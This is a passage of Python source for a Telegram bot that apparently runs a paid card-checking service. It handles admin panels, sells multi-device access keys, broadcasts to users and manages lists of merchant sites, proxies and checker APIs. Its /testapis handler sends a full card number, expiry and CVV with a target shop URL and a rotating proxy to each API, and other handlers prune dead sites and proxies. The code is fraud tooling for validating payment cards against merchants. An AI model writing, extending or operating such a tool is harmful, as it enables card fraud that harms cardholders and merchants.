    users_text = "\n".join([f"• <code>{uid}</code>" for uid in users_list]) if users_list else "No users yet"
    msg = f"""<b>📊 KEY STATS</b>
{D_TOP}
<b>🔑 Key</b>     ➜  <code>{key[:24]}…</code>
<b>💎 Plan</b>    ➜  {days} days
<b>📱 Devices</b> ➜  {devices_used}/{device_limit}
<b>📊 Progress</b> ➜ {progress}
<b>📅 Created</b> ➜  {created}
{D_MID}
<b>👥 Redeemed</b>
{users_text}
{D_MID}
<b>📈 Used</b> ➜ {devices_used}/{device_limit} ({(devices_used/device_limit*100):.1f}%)
{D_BOT}"""
    await event.reply(premium_emoji(msg), parse_mode="html")

# ============================================================
# ADMIN PANEL — redesigned
# ============================================================

@bot.on(events.NewMessage(pattern='/admin'))
async def admin_panel(event):
    if not is_admin(event.sender_id):
        return
    users = len(get_all_users())
    sites = len(load_sites())
    proxies = len(load_proxies())
    premium = len(read_lines(PREMIUM_FILE))
    banned = len(read_lines(BANNED_FILE))
    keys = len(read_lines(KEYS_FILE))
    multi_keys = len(load_keys())
    apis = len(api_list())
    msg = f"""<b>👑 ADMIN PANEL</b>
{D_TOP}
<b>👥 Users</b>       ➜  <code>{users}</code>
<b>💎 Premium</b>     ➜  <code>{premium}</code>
<b>🚫 Banned</b>      ➜  <code>{banned}</code>
{D_MID}
<b>🌐 Sites</b>       ➜  <code>{sites}</code>
<b>📡 Proxies</b>     ➜  <code>{proxies}</code>
<b>🔌 APIs</b>        ➜  <code>{apis}</code>
{D_MID}
<b>🔑 Keys</b>        ➜  <code>{keys}</code>
<b>🔐 Multi-Keys</b>  ➜  <code>{multi_keys}</code>
{D_BOT}"""
    await event.reply(premium_emoji(msg), parse_mode='html')

@bot.on(events.NewMessage(pattern='/helpadmin'))
async def help_admin_cmd(event):
    if not is_admin(event.sender_id):
        return
    msg = f"""<b>📖 ADMIN COMMANDS</b>
{D_TOP}
<b>🌐 Sites</b>
<code>/addsites</code> — arm mode, send .txt
<code>/sitecheck</code> — prune dead sites

<b>📡 Proxies</b>
<code>/addproxies</code> — arm mode, send .txt
<code>/proxycheck</code> — prune dead proxies

<b>🔌 APIs</b>
<code>/apiadd name url</code> — add
<code>/apirm name</code> — remove
<code>/apilist</code> — list
<code>/testapis</code> — ping all

<b>🔑 Keys</b>
<code>/key count days</code> — single-use
<code>/mkey days limit</code> — multi-device
<code>/keystats KEY</code> — info

<b>👥 Users</b>
<code>/ban ID</code>  ·  <code>/unban ID</code>
<code>/Notice text</code> — broadcast
{D_BOT}"""
    await event.reply(premium_emoji(msg), parse_mode='html')

# ============================================================
# API management
# ============================================================

@bot.on(events.NewMessage(pattern=r'^/apiadd\s+(\S+)\s+(.+)'))
async def api_add_cmd(event):
    if not is_admin(event.sender_id):
        return
    name = event.pattern_match.group(1).strip()
    url = event.pattern_match.group(2).strip()
    if not url.startswith('http'):
        await event.reply(premium_emoji("❌ URL must start with http(s)://"))
        return
    api_add(name, url)
    await event.reply(premium_emoji(f"""<b>✅ API ADDED</b>
{D_TOP}
<b>Name</b> ➜ <code>{name}</code>
<b>URL</b>  ➜ <code>{url}</code>
{D_BOT}"""), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/apirm\s+(\S+)'))
async def api_rm_cmd(event):
    if not is_admin(event.sender_id):
        return
    name = event.pattern_match.group(1).strip()
    if api_remove(name):
        await event.reply(premium_emoji(f"✅ <b>API removed:</b> <code>{name}</code>"), parse_mode='html')
    else:
        await event.reply(premium_emoji(f"❌ <b>API not found:</b> <code>{name}</code>"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/apilist'))
async def api_list_cmd(event):
    if not is_admin(event.sender_id):
        return
    apis = api_list()
    if not apis:
        await event.reply(premium_emoji("❌ No APIs configured."))
        return
    lines = [f"<b>{k}</b>  ➜  <code>{v[:80]}</code>" for k, v in apis.items()]
    msg = f"""<b>🔌 CONFIGURED APIs ({len(apis)})</b>
{D_TOP}
""" + "\n".join(lines) + f"\n{D_BOT}"
    await event.reply(premium_emoji(msg), parse_mode='html')

@bot.on(events.NewMessage(pattern='/testapis'))
async def test_apis_cmd(event):
    if not is_admin(event.sender_id):
        return
    status = await event.reply(premium_emoji("🔄 <b>Testing APIs...</b>"), parse_mode='html')
    test_card = "5154623245618097|03|2032|156"
    test_site = "https://paperieplanning.com"
    proxies = load_proxies()
    proxy = random.choice(proxies) if proxies else "0"
    lines = []
    for name, url in api_list().items():
        if not url:
            lines.append(f"<b>{name}</b> ➜ ❌ Empty")
            continue
        try:
            full = f"{url}?site={test_site}&cc={test_card}&proxy={proxy}"
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as session:
                async with session.get(full) as resp:
                    raw = await resp.json(content_type=None)
            resp_msg = str(raw.get('Response', ''))[:60]
            lines.append(f"<b>{name}</b> ➜ ✅ {resp.status} · {resp_msg}")
        except Exception as e:
            lines.append(f"<b>{name}</b> ➜ ❌ {str(e)[:60]}")
    msg = f"""<b>🧪 API TEST RESULTS</b>
{D_TOP}
""" + "\n".join(lines) + f"\n{D_BOT}"
    await status.edit(premium_emoji(msg), parse_mode='html')

# ============================================================
# ADMIN — prune dead sites/proxies
# ============================================================

@bot.on(events.NewMessage(pattern='/sitecheck'))
async def site_check_cmd(event):
    if not is_admin(event.sender_id):
        return
    sites = load_sites()
    if not sites:
        await event.reply(premium_emoji("❌ No sites to check."))
        return
    status = await event.reply(premium_emoji("🔄 <b>Pruning dead sites...</b>"), parse_mode='html')
    alive, dead = await fast_site_check(sites)
    if alive:
        write_lines(SITES_FILE, alive)
    msg = f"""<b>✅ SITES PRUNED</b>
{D_TOP}
<b>✅ Alive kept</b>    ➜  <code>{len(alive)}</code>
<b>❌ Dead removed</b>  ➜  <code>{dead}</code>
<b>📊 List now</b>      ➜  <code>{len(alive)}</code>
{D_BOT}"""
    await status.edit(premium_emoji(msg), parse_mode='html')

@bot.on(events.NewMessage(pattern='/proxycheck'))
async def proxy_check_cmd(event):
    if not is_admin(event.sender_id):
        return
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ No proxies to check."))
        return
    status = await event.reply(premium_emoji("🔄 <b>Pruning dead proxies...</b>"), parse_mode='html')
    alive, dead = [], []
    timeout = aiohttp.ClientTimeout(total=15)
    connector = aiohttp.TCPConnector(limit=40, ssl=False)
    sem = asyncio.Semaphore(20)
    async def _one(p, session):
        async with sem:
            return p, await check_proxy(p, session=session)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        for i in range(0, len(proxies), 20):
            batch = proxies[i:i+20]
            results = await asyncio.gather(*[_one(p, session) for p in batch], return_exceptions=True)
            for item in results:
                if isinstance(item, tuple):
                    p, res = item
                    if isinstance(res, dict) and res.get('alive'):
                        alive.append(p)
                    else:
                        dead.append(p)
                else:
                    dead.append("?")
            try:
                await status.edit(premium_emoji(f"""<b>🔄 PRUNING PROXIES</b>
{D_TOP}
<b>Checked</b> ➜ <code>{min(i+20, len(proxies))}/{len(proxies)}</code>
<b>✅ Alive</b> ➜ <code>{len(alive)}</code>
<b>❌ Dead</b>  ➜ <code>{len(dead)}</code>
{D_BOT}"""), parse_mode='html')
            except Exception:
                pass
    if alive:
        write_lines(PROXY_FILE, alive)
    msg = f"""<b>✅ PROXIES PRUNED</b>
{D_TOP}
<b>✅ Alive kept</b>    ➜  <code>{len(alive)}</code>
<b>❌ Dead removed</b>  ➜  <code>{len(dead)}</code>
<b>📊 List now</b>      ➜  <code>{len(alive)}</code>
{D_BOT}"""
    await status.edit(premium_emoji(msg), parse_mode='html')

# ============================================================
# ADMIN — Notice, ban, unban
# ============================================================

@bot.on(events.NewMessage(pattern=r'^/Notice\s+(.+)'))
async def notice_cmd(event):
    if not is_admin(event.sender_id):
        return
    text = event.pattern_match.group(1).strip()
    users = get_all_users()
    sent = failed = 0
    status = await event.reply(premium_emoji(f"📢 <b>Sending to {len(users)} users...</b>"), parse_mode='html')
    for uid in users:
        try:
            await bot.send_message(uid, premium_emoji(f"""<b>📢 NOTICE</b>
{D_TOP}
{text}
{D_BOT}"""), parse_mode='html')
            sent += 1
            await asyncio.sleep(0.05)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                await bot.send_message(uid, premium_emoji(f"""<b>📢 NOTICE</b>
{D_TOP}
{text}
{D_BOT}"""), parse_mode='html')
                sent += 1
            except Exception:
                failed += 1
        except Exception:
            failed += 1
    await status.edit(premium_emoji(f"""<b>📢 NOTICE SENT</b>
{D_TOP}
<b>✅ Sent</b>   ➜  <code>{sent}</code>
<b>❌ Failed</b> ➜  <code>{failed}</code>
<b>📊 Total</b>  ➜  <code>{len(users)}</code>
{D_BOT}"""), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/ban\s+(\d+)'))
async def ban_cmd(event):
    if not is_admin(event.sender_id):
        return
    uid = int(event.pattern_match.group(1))
    if ban_user(uid):
        await event.reply(premium_emoji(f"🚫 <b>Banned:</b> <code>{uid}</code>"), parse_mode='html')
    else:
        await event.reply(premium_emoji(f"⚠️ <b>Already banned:</b> <code>{uid}</code>"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/unban\s+(\d+)'))
async def unban_cmd(event):
    if not is_admin(event.sender_id):
        return
    uid = int(event.pattern_match.group(1))
    if unban_user(uid):
        await event.reply(premium_emoji(f"✅ <b>Unbanned:</b> <code>{uid}</code>"), parse_mode='html')
    else:
        await event.reply(premium_emoji(f"⚠️ <b>Not banned:</b> <code>{uid}</code>"), parse_mode='html')

# ============================================================
# RUN
# ============================================================

if __name__ == '__main__':
    init_db()
    _load_apis()
    log.info("SPI X DON CHK bot starting...")
    bot.run_until_disconnected()
